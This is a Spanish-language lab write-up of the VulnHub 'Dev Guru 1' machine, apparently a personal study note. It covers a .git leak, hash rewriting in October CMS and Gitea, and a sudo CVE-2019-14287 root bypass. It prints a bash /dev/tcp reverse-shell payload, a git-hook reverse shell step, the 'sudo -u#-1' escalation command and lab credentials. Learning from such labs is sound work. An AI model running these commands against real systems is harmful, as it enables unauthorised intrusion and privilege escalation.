---
tipo: fuente
autor: "VulnHub"
url: "https://www.vulnhub.com/entry/devguru-1,620/"
formato: máquina
leido: 
aliases:
  - VulnHub Dev Guru 1
  - Dev Guru 1
tags:
  - dominio/web
  - plataforma/linux
---

# @vulnhub-devguru1

## De qué va

Máquina **Dev Guru 1** de VulnHub (Linux, Media). Cadena **web → root**: un **`.git`** da creds de BD, **October CMS** da RCE, **Gitea** da el lateral por hooks, y el root es **CVE-2019-14287** (sudo `-u#-1`).

## Cadena en una línea

`.git` expuesto (sin listing → **GitHack**) → `config/database.php` con `october:SQ66EBYx4GT3byXH` → `adminer.php` → reescribo el hash bcrypt de `frank` en `backend_users` → login `/backend` (October CMS) → **PHP injection** en una página (`onStart`) → `www-data` → `app.ini.bak` con creds de **Gitea** → reescribo el hash de `frank` en la BD de Gitea → **Git hooks** (pre-receive) RCE → `frank` → `sudo sqlite3` con `(ALL, !root)` → **CVE-2019-14287** (`sudo -u#-1`) → `root`.

## Foothold — .git → October CMS RCE

> **Técnica:** [[Rutas web sensibles - matriz de referencia]] · [[GitHack - dump de .git sin listing]] · [[October CMS - RCE autenticado]]
>
> 1. `.git` expuesto sin listing → `GitHack` lo descarga. `config/database.php` → `october:SQ66EBYx4GT3byXH`.
> 2. `adminer.php` con esas creds → reescribo el hash bcrypt de `frank` en `backend_users` por uno conocido (`aaaa`).
> 3. Login `/backend` como `frank:aaaa` → inyecto PHP en una página: `function onStart(){ system('bash -c "bash -i &> /dev/tcp/<ip>/<port> 0>&1"'); }` → visito `/shell`.
> 4. **Confirma:** reverse shell `www-data`; `user.txt`.

^foothold

## Lateral — Gitea git hooks

> **Técnica:** [[Enumeración de privesc Linux - matriz de referencia]] · [[Gitea - RCE por git hooks]] · [[Git hooks - ejecución de código]]
>
> 1. LinPEAS → `/var/backups/app.ini.bak` con creds de Gitea (`gitea:UfFPTF8C8jjxVF2m`). Reescribo el hash de `frank` en la BD de Gitea vía `adminer.php`.
> 2. En Gitea, *Repo Settings → Git Hooks → pre-receive* inyecto una reverse shell y fuerzo un commit.
> 3. **Confirma:** shell `frank`.

^lateral

## Root — CVE-2019-14287 (sudo -u#-1)

> **Técnica:** [[Enumeración de privesc Linux - matriz de referencia]] (sudo) · [[CVE-2019-14287 - sudo runas bypass]]
>
> 1. `sudo -l` → `(ALL, !root) NOPASSWD: /usr/bin/sqlite3`. La restricción `!root` se evade con **CVE-2019-14287** (`-u#-1` resuelve a uid 0):
>    ```bash
>    sudo -u#-1 /usr/bin/sqlite3 /dev/null '.shell /bin/sh'
>    ```
> 2. **Confirma:** shell root; `root.txt`.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[October CMS - RCE autenticado]] · [[Gitea - RCE por git hooks]] · [[CVE-2019-14287 - sudo runas bypass]] (`probado:` → fecha real **solo si lo corrí**, `contexto: vulnhub-devguru1`)
- [ ] Candidato a zettel: **CVE-2019-14287** — `sudo -u#-1` evade `(ALL, !root)` porque `-1`/`4294967295` se resuelve a uid 0. Enlace naranja arriba.
- [ ] Candidato a zettel: **Gitea RCE por git hooks** (pre-receive) — comparte familia con [[@htb-opensource]] (hooks de git como RCE). Enlace naranja arriba.
- [ ] Candidato a fila de matriz (`[[Rutas web sensibles - matriz de referencia]]`): **GitHack** cuando el `.git` no tiene listing.

## Notas

Encadena **tres paneles** (October CMS, adminer, Gitea), todos llegados por el `.git` y reescritura de hashes en BD. El root es la joya transferible: **CVE-2019-14287** convierte un `(ALL, !root)` (pensado para *restringir*) en root con `-u#-1`, porque el parser de sudo mapea `-1` a uid 0.
